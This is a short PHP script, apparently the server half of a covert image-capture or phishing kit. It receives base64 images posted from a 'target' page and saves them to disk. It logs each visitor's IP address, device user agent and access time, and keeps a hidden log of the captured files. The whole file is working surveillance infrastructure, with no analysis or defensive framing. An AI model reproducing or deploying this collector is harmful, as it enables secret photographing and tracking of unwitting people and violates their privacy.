<?php
// PHP script to receive and save images from the target

$saveDir = __DIR__ . '/images';
if (!is_dir($saveDir)) {
    mkdir($saveDir, 0775, true);
}

$client_ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown IP';
$capture_time = date('Y-m-d H:i:s');
$file_stamp = date('Y-m-d_H-i-s');
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown Device';

if (isset($_POST['image_data'])) {
    $imageData = $_POST['image_data'];
    $imageData = str_replace('data:image/png;base64,', '', $imageData);
    $imageData = str_replace(' ', '+', $imageData);
    $imageBinary = base64_decode($imageData);

    $baseName = 'image_' . $file_stamp . '_' . uniqid() . '.png';
    $filePath = $saveDir . '/' . $baseName;

    if ($imageBinary !== false && file_put_contents($filePath, $imageBinary) !== false) {
        $log_data = "[IP RECORD] Time: $capture_time | IP: $client_ip | Device: $user_agent | File: $filePath\n";
        file_put_contents(__DIR__ . '/ip_logs.txt', $log_data, FILE_APPEND | LOCK_EX);

        file_put_contents(
            __DIR__ . '/.session_captures.log',
            $filePath . "\n",
            FILE_APPEND | LOCK_EX
        );
    }
} else {
    $log_data = "[IP ACCESS] Time: $capture_time | IP: $client_ip | Device: $user_agent\n";
    file_put_contents(__DIR__ . '/ip_logs.txt', $log_data, FILE_APPEND | LOCK_EX);
}
